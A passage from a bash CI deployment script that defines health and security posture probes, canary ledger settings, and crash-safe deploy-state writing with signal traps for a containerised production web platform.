  logger -t "$LOG_TAG" "pqc_runtime_probe node=$v_node openssl=$v_openssl ssh_ver=$v_ssh_ver ssh_mlkem=$v_ssh_mlkem origin_kex_cap=$v_origin_kex"
  return 0
}

# Pre-canary mirror-1 env-file posture check (#11637 / #13946, CTO-2 limb 2).
# Parses $ENV_FILE line-by-line (never sources it, never prints any value), applying docker
# --env-file last-entry-wins semantics for FLAG_CREDENTIAL_BROKER and FLAGSMITH_ENVIRONMENT_KEY.
# Non-blocking (`|| true` at call site, always returns 0; wg-dark-launch-deploy-gates).
broker_mirror_env_check() {
  local env_file="${1:-}"
  local line key val
  local broker_raw="" broker_seen=0 flagsmith_present=0
  local broker_state="unset" msg

  if [[ -n "$env_file" && -r "$env_file" ]]; then
    while IFS= read -r line || [[ -n "$line" ]]; do
      line="${line%$'\r'}"
      [[ "$line" =~ ^[[:space:]]*(#|$) ]] && continue
      [[ "$line" == *=* ]] || continue
      key="${line%%=*}"
      val="${line#*=}"
      case "$key" in
        FLAG_CREDENTIAL_BROKER)
          broker_seen=1
          val="${val#"${val%%[![:space:]]*}"}"
          val="${val%"${val##*[![:space:]]}"}"
          broker_raw="$val"
          ;;
        FLAGSMITH_ENVIRONMENT_KEY)
          val="${val#"${val%%[![:space:]]*}"}"
          val="${val%"${val##*[![:space:]]}"}"
          if [[ -n "$val" ]]; then
            flagsmith_present=1
          else
            flagsmith_present=0
          fi
          ;;
      esac
    done < "$env_file"
  fi

  if [[ "$broker_seen" -eq 0 || -z "$broker_raw" ]]; then
    broker_state="unset"
  elif [[ "$broker_raw" == "0" ]]; then
    broker_state="0"
  elif [[ "$broker_raw" == "1" ]]; then
    broker_state="1"
  else
    broker_state="other"
  fi

  if [[ "$broker_state" == "1" && "$flagsmith_present" -eq 0 ]]; then
    msg="broker_mirror_env_check status=misconfigured reason=missing_flagsmith_key flag_credential_broker=1 flagsmith_key_present=0"
    printf '%s\n' "$msg"
    logger -t "$LOG_TAG" -p user.err "$msg" || true
  else
    msg="broker_mirror_env_check status=ok flag_credential_broker=$broker_state flagsmith_key_present=$flagsmith_present"
    printf '%s\n' "$msg"
    logger -t "$LOG_TAG" "$msg" || true
  fi
  return 0
}

# Post-swap core-dump posture telemetry (#13946 D2).
# Reads container PID 1 Max core file size via bounded docker exec and classifies host
# core_pattern strictly as piped=true|false|unknown without ever emitting raw host text. The field
# covers sockets too: for a leading `|` or `@` the kernel ignores the core size limit.
# status=ok needs both limits at 0 and exactly the value core-pattern-harden.sh sets. So warn with
# 0, 0 and piped=false means one thing: a plain path that is not ours.
# Non-blocking (`|| true` at call site, always returns 0; wg-dark-launch-deploy-gates).
core_dump_posture_probe() {
  local container="${PROD_CONTAINER:-soleur-web-platform}"
  local core_pattern_path="${CORE_PATTERN_PATH:-/proc/sys/kernel/core_pattern}"
  local limits_out="" limits_line="" rest="" raw_soft="" raw_hard=""
  local soft="unknown" hard="unknown" piped="unknown" raw_pattern=""
  local status="warn" msg

  limits_out="$(timeout 8 docker exec "$container" grep '^Max core file size' /proc/1/limits 2>/dev/null)" || limits_out=""
  IFS= read -r limits_line <<<"$limits_out"
  if [[ "$limits_line" == "Max core file size"* ]]; then
    rest="${limits_line#Max core file size}"
    read -r raw_soft raw_hard _ <<<"$rest"
    if [[ "${raw_soft:-}" == "unlimited" || "${raw_soft:-}" =~ ^[0-9]{1,20}$ ]]; then
      soft="$raw_soft"
    fi
    if [[ "${raw_hard:-}" == "unlimited" || "${raw_hard:-}" =~ ^[0-9]{1,20}$ ]]; then
      hard="$raw_hard"
    fi
  fi

  if [[ -r "$core_pattern_path" ]]; then
    IFS= read -r raw_pattern < "$core_pattern_path" || true
    if [[ "$raw_pattern" == \|* || "$raw_pattern" == @* ]]; then
      piped="true"
    elif [[ -n "$raw_pattern" ]]; then
      piped="false"
    fi
  fi

  if [[ "$soft" == "0" && "$hard" == "0" && "$raw_pattern" == /nonexistent/core ]]; then
    status="ok"
  fi

  msg="core_dump_posture_probe status=$status core_limit_soft=$soft core_limit_hard=$hard core_pattern_piped=$piped"
  printf '%s\n' "$msg"
  logger -t "$LOG_TAG" "$msg" || true
  return 0
}

# Memory of the OUTGOING production container, read once per deploy (#13946 R16 baseline).
# Bounds: at most 3,072 MiB working set, at least 1,024 MiB available on the host. An OOM kill, a
# restart or a missing field also gives status=warn; none of them fails the deploy. peak_mib counts
# page cache and working_set_mib does not, so the two are not comparable. Closed grammar: every value is digits or
# `unknown`, `read=` says why one is missing, and no docker or cgroup text is ever printed.
#
# The call site is `( container_memory_probe ) || true`, unlike the probes above: this one does
# arithmetic, and `|| true` alone does not contain an arithmetic error under set -euo pipefail.
container_memory_probe() {
  local container="${PROD_CONTAINER:-soleur-web-platform}"
  local meminfo_path="${MEMINFO_PATH:-/proc/meminfo}" cg=/sys/fs/cgroup
  local counter='^(0|[1-9][0-9]{0,17})$' mib=1048576
  local started_re='^20[0-9]{2}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}(\.[0-9]+)?Z$'
  local out="" rc=0 line val key name read_state="" status="warn" msg
  local current="" inactive="" working="" peak="" limit="" oom="" restarts="" started="" avail="" uptime="" since

  out="$(timeout 8 docker inspect --type container --format '{{.RestartCount}} {{.State.StartedAt}}' "$container" 2>&1)" || rc=$?
  if [[ "$rc" -ne 0 ]]; then
    read_state="inspect_failed"
    [[ "$out" == *"No such container"* ]] && read_state="no_container"
  else
    read -r val started _ <<<"${out##*$'\n'}" || true
    [[ "$val" =~ $counter ]] && restarts="$val"
    if [[ "$started" =~ $started_re ]]; then
      # No fraction, no T, no Z: the plain form every `date` reads. -u makes it UTC.
      since="$(date -u -d "${started:0:10} ${started:11:8}" +%s 2>/dev/null)" || since=""
      val="${EPOCHSECONDS:-}"
      if [[ "$since" =~ $counter && "$val" =~ $counter ]] && ((10#$val >= 10#$since)); then
        uptime=$((10#$val - 10#$since))
      fi
    fi

    # One absent file makes grep exit 2 and must blank only its own field, so the output is kept.
    rc=0
    out="$(timeout 8 docker exec "$container" grep -HE '^([0-9]+|(inactive_file|oom_kill) [0-9]+)$' \
      "$cg/memory.current" "$cg/memory.peak" "$cg/memory.max" "$cg/memory.stat" "$cg/memory.events" 2>/dev/null)" || rc=$?
    while IFS= read -r line; do
      key="${line%%:*}"
      val="${line#*:}"
      name="${val% *}"
      val="${val##* }"
      [[ "$val" =~ $counter ]] || continue
      case "$key:$name" in
        "$cg/memory.current:$val") current="$val" ;;
        "$cg/memory.peak:$val") peak="$val" ;;
        "$cg/memory.max:$val") limit="$val" ;;
        "$cg/memory.stat:inactive_file") inactive="$val" ;;
        "$cg/memory.events:oom_kill") oom="$val" ;;
      esac
    done <<<"$out"
    if [[ "$rc" -eq 124 || "$rc" -ge 125 || -z "$current$peak$limit$inactive$oom" ]]; then
      read_state="exec_failed"
    fi
  fi

  if [[ -n "$current" && -n "$inactive" ]]; then
    working=$((10#$current > 10#$inactive ? (10#$current - 10#$inactive + mib - 1) / mib : 0))
  fi
  [[ -z "$peak" ]] || peak=$(((10#$peak + mib - 1) / mib))
  [[ -z "$limit" ]] || limit=$((10#$limit / mib))
  if [[ -r "$meminfo_path" ]]; then
    while read -r key val _; do
      if [[ "$key" == "MemAvailable:" && "$val" =~ $counter ]]; then avail=$((10#$val / 1024)); fi
    done <"$meminfo_path"
  fi

  if [[ -z "$read_state" ]]; then
    read_state="ok"
    for val in "$working" "$peak" "$limit" "$oom" "$restarts" "$avail" "$uptime"; do
      [[ -n "$val" ]] || read_state="partial"
    done
  fi
  if [[ "$read_state" == "ok" ]] && ((working <= 3072 && avail >= 1024 && 10#$oom == 0 && 10#$restarts == 0)); then
    status="ok"
  fi

  msg="container_memory_probe status=$status read=$read_state working_set_mib=${working:-unknown} peak_mib=${peak:-unknown} limit_mib=${limit:-unknown} oom_kills=${oom:-unknown} restarts=${restarts:-unknown} host_available_mib=${avail:-unknown} uptime_s=${uptime:-unknown}"
  printf '%s\n' "$msg"
  logger -t "$LOG_TAG" "$msg" || true
  return 0
}

# -----------------------------------------------------------------------------
# Cron drain (#5669 / ADR-078)
# -----------------------------------------------------------------------------
# Every prod swap stops the container (`docker stop --time=12 soleur-web-platform`
# below), killing any in-flight cron `claude` child — the
# _cron-claude-eval-substrate.ts:706 "spawn cwd … no longer exists" symptom. The
# drain gate (in the swap block) waits for any live claude child to finish before
# the stop, and writes a host-mounted lease so NEW cron runs defer meanwhile.
#
# CRON_DRAIN_TIMEOUT = MAX of every per-function maxTurnDurationMs
# (cron-growth-audit = 70min/4200s; ci-deploy.test.sh asserts ≥ that max). Env-
# overridable pure timing knobs (ADR-062 PROD_MEMORY_CAP precedent — NOT Doppler
# secrets). The wrapper wall-clock (ci-deploy-wrapper.sh `timeout`) and the three
# web-platform-release.yml poll windows are raised in lockstep to 4800s ≥
# CRON_DRAIN_TIMEOUT + overhead (ci-deploy-wrapper.test.sh Test 6 enforces parity).
CRON_DRAIN_TIMEOUT="${CRON_DRAIN_TIMEOUT:-4200}"
CRON_DRAIN_POLL="${CRON_DRAIN_POLL:-10}"
CRON_DRAIN_PROBE_TIMEOUT="${CRON_DRAIN_PROBE_TIMEOUT:-10}"
# Lease basename MUST match _cron-shared.ts DEPLOY_LEASE_BASENAME; host
# /mnt/data/workspaces == container /workspaces (-v mount at the docker run).
# Test harness overrides both paths to a tmpdir.
CRON_DEPLOY_LEASE_FILE="${CRON_DEPLOY_LEASE_FILE:-/mnt/data/workspaces/.deploy-lease}"
CRON_DRAIN_STATE_FILE="${CRON_DRAIN_STATE_FILE:-/var/run/ci-deploy-cron-drain.json}"
# Faithful sandbox canary verdict (#5875 / ADR-079). Written per deploy, surfaced
# on /hooks/deploy-status by cat-deploy-state.sh (sandbox_canary_json).
# DURABLE on purpose (NOT /var/run tmpfs like CRON_DRAIN/SECCOMP below): this file
# alone carries the CROSS-DEPLOY soak accumulator (consecutive_pass + first_pass_at,
# see write_sandbox_canary_state). tmpfs is wiped on every reboot, which would
# silently reset the "≥5 greens over ≥3 days" soak (#5889) to zero and lose the
# span clock — the soak could then never complete on a host that reboots inside
# the window. /mnt/data is the durable Hetzner volume (deploy-owned, cloud-init
# `chown -R deploy:deploy /mnt/data`, in webhook.service ReadWritePaths), same
# durability tier as CRON_DEPLOY_LEASE_FILE. Reader default MUST match
# cat-deploy-state.sh sandbox_canary_json().
SANDBOX_CANARY_STATE_FILE="${SANDBOX_CANARY_STATE_FILE:-/mnt/data/ci-deploy-sandbox-canary.json}"
# Where the canary payload + fixture live INSIDE the image (Dockerfile COPY).
SANDBOX_CANARY_MJS="${SANDBOX_CANARY_MJS:-/app/scripts/sandbox-canary.mjs}"
# Cross-workspace isolation probe verdict (#2640). Written per deploy by
# write_workspace_isolation_state, surfaced on /hooks/deploy-status by
# cat-deploy-state.sh (workspace_isolation_json). DURABLE on purpose, same
# /mnt/data rationale as SANDBOX_CANARY_STATE_FILE directly above: this file
# alone carries the probe's CROSS-DEPLOY soak accumulator (consecutive_pass +
# first_pass_at) — a tmpfs wipe would silently reset the promotion soak. Reader
# default MUST match cat-deploy-state.sh workspace_isolation_json().
WORKSPACE_ISOLATION_STATE_FILE="${WORKSPACE_ISOLATION_STATE_FILE:-/mnt/data/ci-deploy-workspace-isolation.json}"
# Host-side cap on the probe's `docker exec` (report-only NFR: the probe adds
# <= ~5 min worst-case to a deploy; the observed direct-tier runtime is seconds
# to low tens). rc 124 is its own verdict class (workspace_isolation_timeout) —
# a wedged suite is a RED verdict, not an infra hiccup. Env-overridable pure
# timing knob (the CRON_DRAIN_TIMEOUT convention), NOT a secret.
WORKSPACE_ISOLATION_TIMEOUT="${WORKSPACE_ISOLATION_TIMEOUT:-300}"
# 0/non-numeric would DISABLE the cap (timeout(1) treats 0 as unbounded) —
# that is the opposite of the knob's contract; fail-safe back to the default.
[[ "$WORKSPACE_ISOLATION_TIMEOUT" =~ ^[1-9][0-9]*$ ]] || WORKSPACE_ISOLATION_TIMEOUT=300
# Aliasing guard: an env override pointing the #2640 ledger at the canary
# ledger would interleave verdict vocabularies (sandbox_broken vs
# workspace_isolation_*) and corrupt both soaks. Warn AND skip the probe
# entirely — a missing arm beats a wrong file.
WORKSPACE_ISOLATION_LEDGER_ALIAS=0
if [[ "$WORKSPACE_ISOLATION_STATE_FILE" == "$SANDBOX_CANARY_STATE_FILE" ]]; then
  WORKSPACE_ISOLATION_LEDGER_ALIAS=1
  logger -t "$LOG_TAG" "WORKSPACE_ISOLATION_STATE_FILE aliases a canary ledger ($WORKSPACE_ISOLATION_STATE_FILE) — workspace-isolation probe SKIPPED: interleaved writes would corrupt both soaks; fix the env override" || true
fi
# Deploy-time SDK Bash smoke verdict (#10453, ADR-079 addendum 2026-10-19). Written per deploy by run_sdk_bash_smoke through
# write_sandbox_canary_state (one atomic write, extra-JSON argument carrying `coverage` and `consecutive_infra_error`),
# surfaced on /hooks/deploy-status by cat-deploy-state.sh (sdk_bash_smoke_json). DURABLE on purpose, same /mnt/data rationale as
# SANDBOX_CANARY_STATE_FILE above: the file alone carries the promotion soak's CROSS-DEPLOY accumulator (consecutive_pass +
# first_pass_at) and the stale-probe counter. Reader default MUST match cat-deploy-state.sh sdk_bash_smoke_json().
SDK_BASH_SMOKE_STATE_FILE="${SDK_BASH_SMOKE_STATE_FILE:-/mnt/data/ci-deploy-sdk-bash-smoke.json}"
# The ledger identity stamp of the smoke (the write_sandbox_canary_state $6 argument). ONE variable for every use in this file;
# cat-deploy-state.sh keeps its own literal (it is a separate script on the host) and ci-deploy.test.sh pins the two equal.
# Changed from `sdk-bash-smoke` when a pass began to need in-sandbox shim evidence: the foreign-ledger guard then restarts the
# promotion soak, so the passes recorded before that do not count. An older image deployed by this script can still add a bare `ok`;
# the #10548 follow-through asks for the evidence on the latest pass.
readonly SDK_BASH_SMOKE_LEDGER_STAMP="sdk-bash-smoke-shim"
# The deploy gate for ONE smoke verdict: `sdk_bash_smoke_failed` with a `shim_bypassed` reason, i.e. Bash works in the new image but
# without its isolation. 0 = the smoke row says what the gate would have done (`would_block=`) and the deploy goes on; 1 = the canary
# is rolled back. A constant: this value is not read from the environment. It decides only what happens after a verdict; a smoke that
# is skipped (the ledger-alias check below) or finds no probe gives no failed verdict to act on. When to set it to 1: #10548, step 1.
readonly SDK_BASH_GATE_ARMED=0
# The probe baked into the image (Dockerfile `COPY --from=builder /app/infra/lib/sdk-bash-probe.mjs`). An image that predates
# it is `smoke_infra_error reason=probe_absent`; test/sdk-bash-probe-parity.test.ts pins this path to the Dockerfile COPY.
SDK_BASH_SMOKE_PROBE="${SDK_BASH_SMOKE_PROBE:-/app/infra/lib/sdk-bash-probe.mjs}"
# Host-side cap on the smoke's PROBE `docker exec`, above the probe's own 120 s internal cap (a hang INSIDE the probe is reported
# by the probe; this fires only when the probe itself is wedged). Same 0/non-numeric fail-safe as WORKSPACE_ISOLATION_TIMEOUT.
SDK_BASH_SMOKE_TIMEOUT="${SDK_BASH_SMOKE_TIMEOUT:-150}"
[[ "$SDK_BASH_SMOKE_TIMEOUT" =~ ^[1-9][0-9]*$ ]] || SDK_BASH_SMOKE_TIMEOUT=150
# Separate, much shorter cap on the PRE-exec (probe presence + container HOME: a `test -f` and a printf). It used to share the
# 150 s cap, so a wedged daemon could burn 150 s before the probe even started. The smoke's total time is therefore bounded
# by SDK_BASH_SMOKE_PREEXEC_TIMEOUT + SDK_BASH_SMOKE_TIMEOUT (170 s by default), plus the bounded DIAG bundle on a failure.
SDK_BASH_SMOKE_PREEXEC_TIMEOUT="${SDK_BASH_SMOKE_PREEXEC_TIMEOUT:-20}"
[[ "$SDK_BASH_SMOKE_PREEXEC_TIMEOUT" =~ ^[1-9][0-9]*$ ]] || SDK_BASH_SMOKE_PREEXEC_TIMEOUT=20
# Aliasing guard (the WORKSPACE_ISOLATION_LEDGER_ALIAS pattern): an env override pointing the smoke ledger at another
# canary ledger would interleave verdict vocabularies and corrupt both soaks. Warn AND skip the smoke.
SDK_BASH_SMOKE_LEDGER_ALIAS=0
if [[ "$SDK_BASH_SMOKE_STATE_FILE" == "$SANDBOX_CANARY_STATE_FILE" || "$SDK_BASH_SMOKE_STATE_FILE" == "$WORKSPACE_ISOLATION_STATE_FILE" ]]; then
  SDK_BASH_SMOKE_LEDGER_ALIAS=1
  logger -t "$LOG_TAG" "SDK_BASH_SMOKE_STATE_FILE aliases another canary ledger ($SDK_BASH_SMOKE_STATE_FILE) — SDK Bash smoke SKIPPED: interleaved writes would corrupt both soaks; fix the env override" || true
fi
# The rc/marker -> verdict mapping, shared with the runtime synthetic (web-bash-synthetic.sh) so the two cannot drift (ADR-079
# "Addendum — 2026-10-22 (#10455 b)"). It sits NEXT TO THIS FILE in both layouts (infra/ in the repo, /usr/local/bin on a host: delivered
# there by the web_bash_synthetic install blocks on running hosts and baked via cloud-init on fresh ones). A host that has this
# script but not yet the lib reports smoke_infra_error reason=verdict_lib_absent (a HOLD, never a rollback): the smoke is
# non-blocking, and it stays blind until the lib lands. KNOWN TRANSITIONAL GAP (recorded in the ADR addendum): this script ships
# through apply-deploy-pipeline-fix.yml while the lib ships only with the install blocks, so the two can land minutes apart; an
# inline fallback copy of the mapping was rejected because a second copy is the drift the lib exists to remove. There is NO
# environment override of the lib path: this script runs as root, and an overridable `source` is arbitrary code execution (the
# runtime synthetic gates its equivalent seam behind --fixture-seams for the same reason). ci-deploy.test.sh hides the lib by
# running a copy of this script from a directory that lacks it.
SDK_BASH_VERDICT_LIB=""
_sbv_here="$(cd "$(dirname "${BASH_SOURCE[0]}")" 2>/dev/null && pwd)" || _sbv_here=""
for _sbv_c in "$_sbv_here/sdk-bash-verdict.sh" /usr/local/bin/sdk-bash-verdict.sh; do
  if [[ -r "$_sbv_c" ]]; then SDK_BASH_VERDICT_LIB="$_sbv_c"; break; fi
done
if [[ -n "$SDK_BASH_VERDICT_LIB" ]]; then
  # shellcheck source=sdk-bash-verdict.sh
  source "$SDK_BASH_VERDICT_LIB" || true
fi
# #8609: the GitHub App key probe baked into the image (Dockerfile `COPY --from=builder
# /app/scripts/github-app-key-probe.mjs ./scripts/…` under WORKDIR /app). soleur-host-bootstrap.sh's
# check and ci-deploy.test.sh Guard 7 (7.w) pin the same path; a drift reads as `probe_absent`.
GITHUB_APP_KEY_PROBE_MJS="${GITHUB_APP_KEY_PROBE_MJS:-/app/scripts/github-app-key-probe.mjs}"
# #8609 (c): the last image digest this host verified under the main-pinned cosign identity
# (verify_image_signature rc 0). The fresh-boot overlay (soleur-host-bootstrap.sh
# github_app_key_boot_finish) hands the App key to the Terraform-pinned image only when its digest
# equals this record. On the durable, deploy-owned /mnt/data volume (the SANDBOX_CANARY_STATE_FILE
# precedent below), written 0600: webhook.service runs ci-deploy as `deploy` under
# ProtectSystem=strict, so a root-owned /var/lib path is not writable here, and a tmpfs one would
# never survive to the only boot that reads it (a replaced host re-attaches this volume).
GITHUB_APP_KEY_VERIFIED_REF_FILE="${GITHUB_APP_KEY_VERIFIED_REF_FILE:-/mnt/data/github-app-key-verified-ref}"
# Loaded seccomp profile hash (#5875 item 4 / ADR-079). The host seccomp profile
# is delivered by terraform_data.docker_seccomp_config; the RUNNING container only
# loads it at `docker run` (--security-opt seccomp=…). To let apply-deploy-pipeline-fix.yml
# assert loaded==committed with NO SSH, ci-deploy.sh records the sha256 of the
# profile file the prod container was JUST started with, surfaced on
# /hooks/deploy-status by cat-deploy-state.sh (seccomp_profile_sha256). Separate
# small state file — /var/run tmpfs is fine here (unlike SANDBOX_CANARY_STATE_FILE):
# this is a per-deploy snapshot with no cross-reboot accumulator, so a reboot
# wiping it before the next deploy re-records it is harmless.
SECCOMP_PROFILE_HOST_PATH="${SECCOMP_PROFILE_HOST_PATH:-/etc/docker/seccomp-profiles/soleur-bwrap.json}"
SECCOMP_PROFILE_STATE_FILE="${SECCOMP_PROFILE_STATE_FILE:-/var/run/ci-deploy-seccomp-profile.json}"

# -----------------------------------------------------------------------------
# Deploy state observability (#2185)
# -----------------------------------------------------------------------------
# adnanh/webhook returns success-http-response-code (202) the moment ci-deploy.sh
# is spawned, independent of our exit code. Silent failures (flock contention,
# Doppler transient, canary rollback) therefore produce 202 with no CI-visible
# signal. We persist structured state to /var/lock/ci-deploy.state so that the
# /hooks/deploy-status webhook endpoint (cat-deploy-state.sh) can surface it.
STATE_FILE="${CI_DEPLOY_STATE:-/var/lock/ci-deploy.state}"
START_TS=$(date +%s)
# These are populated as the script parses SSH_ORIGINAL_COMMAND; surfaced in state.
COMPONENT=""
IMAGE=""
TAG=""
# #8609: the probe's closed `rejected` sub-reason (github-app-key-probe.mjs REJECT_REASONS, plus
# no_verdict when the exec produced no verdict line, unspecified for a bare `rejected` line). Reset like the three fields at the top.
GITHUB_APP_KEY_PROBE_REASON=""
# #10934 (CTO R2): the stage the Inngest https self-gate's LAST attempt reached (_inngest_link_selfgate_phase's closed set). Assigned ONLY
# by the self-gate's failure tail, reset at the top of resolve_inngest_link, and written by write_state as the closed-enum deploy-state key
# `inngest_link_selfgate_phase` (ABSENT when empty). The run-log reason stays the constant inngest_link_selfgate_failed.
INNGEST_LINK_SELFGATE_PHASE=""
# The result of `flush-count` (#12870), the deploy-state key `flush_count` (ABSENT for every other action). Assigned ONLY from the jq
# reducer in flush_count_reduce, whose output holds integers, closed-enum words and the host key, so write_state may splice it.
FLUSH_COUNT_JSON=""

# _gak_enum <value> <a|b|…>: <value> when it is one of the alternatives, else `invalid`. write_state
# splices these fields into JSON unescaped, so only a closed-enum value may reach it.
_gak_enum() {
  if [[ -n "$1" && "|$2|" == *"|$1|"* ]]; then printf '%s' "$1"; else printf 'invalid'; fi
}

# write_state always returns 0 so a failure inside state-writing (e.g. disk-full)
# never converts an explicit failure reason into an "unhandled" trap on re-entry.
# Mktemp/mv themselves are logged to syslog if they fail, so the problem remains
# visible via journalctl -u webhook.
write_state() {
  local exit_code="$1"
  local reason="${2:-}"
  local tmp
  tmp=$(mktemp "${STATE_FILE}.XXXXXX" 2>/dev/null) || {
    logger -t "$LOG_TAG" "write_state: mktemp failed for STATE_FILE=$STATE_FILE"
    return 0
  }
  # #8609: the GitHub App key fields ride only a deploy that reached the overlay (an ABSENT key =
  # never ran, the cat-deploy-state convention). Each is checked against its closed enum here, so
  # an unexpected value is written as `invalid`, never spliced into the JSON.
  local gak=""
  if [[ -n "${GITHUB_APP_KEY_FETCH:-}" ]]; then
    gak=",\"github_app_key_source\":\"$(_gak_enum "${GITHUB_APP_KEY_SOURCE:-}" 'prd|isolated')\""
    gak+=",\"github_app_key_fetch\":\"$(_gak_enum "$GITHUB_APP_KEY_FETCH" 'no_token|env_hijack|unverified_image|failed|merge_failed|ok')\""
    gak+=",\"github_app_key_probe\":\"$(_gak_enum "${GITHUB_APP_KEY_PROBE:-}" 'not_run|missing|ok|rejected|transport|absent')\""
    if [[ -n "${GITHUB_APP_KEY_PROBE_REASON:-}" ]]; then
      gak+=",\"github_app_key_probe_reason\":\"$(_gak_enum "$GITHUB_APP_KEY_PROBE_REASON" 'no_app_id|unparseable_key|http_401|http_404|wrong_app|http_other|unspecified|no_verdict')\""
    fi
  fi
  # #10934: the self-gate's stage rides ONLY a deploy whose https self-gate failed (ABSENT otherwise, the same convention), as a
  # closed-enum value checked here like the fields above, so an unexpected value is written as `invalid`, never spliced into the JSON.
  local sgp=""
  if [[ -n "${INNGEST_LINK_SELFGATE_PHASE:-}" ]]; then
    sgp=",\"inngest_link_selfgate_phase\":\"$(_gak_enum "$INNGEST_LINK_SELFGATE_PHASE" 'connect|handshake|verify|ca_file|request|status|unknown')\""
  fi
  local fc=""
  if [[ -n "${FLUSH_COUNT_JSON:-}" ]]; then fc=",\"flush_count\":${FLUSH_COUNT_JSON}"; fi
  # #8743 Phase 2 (ADR-068 constraint (c)): persist `fanout_peers` — the
  # EFFECTIVE SOLEUR_DEPLOY_PEERS list (blank-stripped, minus this host's own
  # IPs) — so cat-deploy-state.sh's `peers` merge knows which peer hosts to
  # poll for the per-host verdict. ABSENT when unset or filtered empty: a
  # deploy-peer-received run never carries it (no re-fan → the merge is inert
  # on a peer and cannot recurse). THE FILTER IS THE SAME ONE fan_out_to_peers
  # applies — keep in sync. Deliberately duplicated rather than shared: the
  # fan-out test harness extracts fan_out_to_peers' body alone.
  local fp=""
  if [[ -n "${SOLEUR_DEPLOY_PEERS:-}" ]]; then
    local _fp_self _fp _fp_csv="" _fp_json="" _fp_arr
    _fp_self=" $(ip -4 -o addr show 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | tr '\n' ' ') "
    # Fail-safe (review finding): when the self-IP probe yields NOTHING the
    # filter below cannot exclude this host's own address, so a persisted list
    # could contain self and make cat-deploy-state.sh's peers merge poll the
    # host's own hook (self-slot recursion). An empty probe persists NO
    # fanout_peers rather than an unfiltered one.
    if [[ -n "${_fp_self// /}" ]]; then
    IFS=',' read -ra _fp_arr <<< "$SOLEUR_DEPLOY_PEERS"
    for _fp in "${_fp_arr[@]}"; do
      _fp="${_fp//[[:space:]]/}"
      [[ -n "$_fp" ]] || continue
      [[ "$_fp_self" == *" $_fp "* ]] && continue
      _fp_csv+="${_fp_csv:+,}$_fp"
    done
    if [[ -n "$_fp_csv" ]]; then
      # JSON-escaped via jq — the peer list is webhook-payload-derived and must
      # never be able to corrupt the state document.
      _fp_json="$(printf '%s' "$_fp_csv" | jq -Rs . 2>/dev/null || true)"
      [[ -n "$_fp_json" ]] && fp=",\"fanout_peers\":$_fp_json"
    fi
    fi
  fi
  # start_ts: schema-stable, consumed by web-platform-release.yml elapsed
  # annotation (#3398). Do NOT rename without updating that workflow.
  printf '{"start_ts":%d,"end_ts":%d,"exit_code":%d,"component":"%s","image":"%s","tag":"%s","reason":"%s"%s%s%s%s}\n' \
    "$START_TS" "$(date +%s)" "$exit_code" "${COMPONENT:-}" "${IMAGE:-}" "${TAG:-}" "$reason" "$gak" "$fp" "$sgp" "$fc" \
    > "$tmp" 2>/dev/null || {
    logger -t "$LOG_TAG" "write_state: printf/redirect failed"
    rm -f "$tmp"
    return 0
  }
  mv "$tmp" "$STATE_FILE" 2>/dev/null || {
    logger -t "$LOG_TAG" "write_state: mv failed"
    rm -f "$tmp"
    return 0
  }
  return 0
}

# final_write_state records an explicit exit and touches a sentinel so the EXIT
# trap does not overwrite the reason with "unhandled". Use at every known failure
# or success exit.
#
# Sentinel is touched BEFORE write_state (issue #2199 fix 2): if SIGKILL lands
# between mv and touch, the EXIT trap would see no sentinel and overwrite the
# just-written explicit reason with "unhandled". Touching first means a kill
# mid-write leaves the sentinel + (possibly old) state rather than no sentinel
# + correct state -- the trap leaves the reason alone either way.
final_write_state() {
  touch "${STATE_FILE}.final" 2>/dev/null || true
  write_state "$1" "$2"
}

# Clear any stale sentinel from a prior SIGKILLed invocation (issue #2199 fix 3).
# Without this, a previous run killed between final_write_state and the EXIT
# trap's `rm -f` leaves the sentinel behind, causing this run's failure reason
# to be silently skipped by the "unhandled" guard below.
rm -f "${STATE_FILE}.final"

# On any non-zero exit that did not call final_write_state, record "unhandled".
# The sentinel file tells us whether an explicit reason was already written.
# We also clear the sentinel so a future run starts clean.
# shellcheck disable=SC2064
trap 'rc=$?; if [ "$rc" -ne 0 ] && [ ! -f "${STATE_FILE}.final" ]; then write_state "$rc" "unhandled"; fi; rm -f "${STATE_FILE}.final"' EXIT

# Wall-clock-induced kill (#3704). When ci-deploy-wrapper.sh hits its 900s
# timeout, it sends SIGTERM to this script. Without a TERM trap, bash dies on
# the default action and leaves the state file at "running" — the workflow
# polls -1 (running) until its own 900s ceiling and exits 1 with no terminal
# reason. With this trap:
#   1. `trap - TERM INT` clears the trap FIRST so a second SIGTERM (e.g.,
#      from the wrapper's --kill-after grace if the body races slow disk)
#      cannot re-enter the handler mid-write.
#   2. final_write_state touches the .final sentinel + writes terminal state
#      so the EXIT trap's "unhandled" branch is skipped, AND the workflow
#      sees exit_code=124 reason=timeout in the very next poll. The EXIT
#      trap WILL still fire after `exit 124` below; the .final sentinel is
#      what keeps it from overwriting reason=timeout with reason=unhandled.
#   3. `pkill -TERM -P $$` sends TERM to every direct child of this bash by
#      PPID (docker pull, docker exec, canary-bundle-claim-check.sh). We
#      use -P (PPID-based) instead of `kill -TERM 0` (PGID-based) because
#      ci-deploy.sh inherits its parent's PGID (webhook.service does not
#      setpgid before fork-exec), so kill 0 would also TERM the webhook
#      listener and cascade restart noise. Empirically verified via
#      parent.sh/child.sh repro before shipping.
#   4. `exit 124` matches GNU timeout(1)'s exit code on SIGTERM-by-timeout,
#      so the workflow's `*)` case statement parses an actionable failure
#      rather than the symptom-only `unhandled`.
#
# CAVEAT: bash defers TERM trap delivery while a foreground command is
# running (e.g., `docker pull` blocked on a network syscall). For the
# hung-foreground case, the wrapper's --kill-after=20s SIGKILL is the
# load-bearing fallback — bash dies, no trap fires, state stays "running",
# and the workflow's Pre-rerun lock probe degrades-permissive past it via
# the elapsed>900s branch. This trap covers the subset of hangs where bash
# IS able to dispatch the trap (between commands, in `wait`, in shell logic).
# shellcheck disable=SC2064
trap 'trap - TERM INT; final_write_state 124 "timeout"; pkill -TERM -P $$ 2>/dev/null || true; exit 124' TERM INT

# Structured error output: on failure, emit the failing line number and exit code.
# In async mode (include-command-output-in-response: false), stderr goes to syslog
# via journalctl -u webhook, not the HTTP response.
trap 'echo "DEPLOY_ERROR: ci-deploy.sh failed at line $LINENO (exit $?)" >&2' ERR

# --- Cron drain helpers (#5669 / ADR-078) ------------------------------------
#
# cron_in_flight: pool-agnostic in-flight detection. claude-eval runs in the
# cron-platform pool (limit:1) AND the agent-runtime pool (limit:50,
# github-on-event.ts / cfo-on-payment-failed.ts) AND cc-soleur-go endpoints —
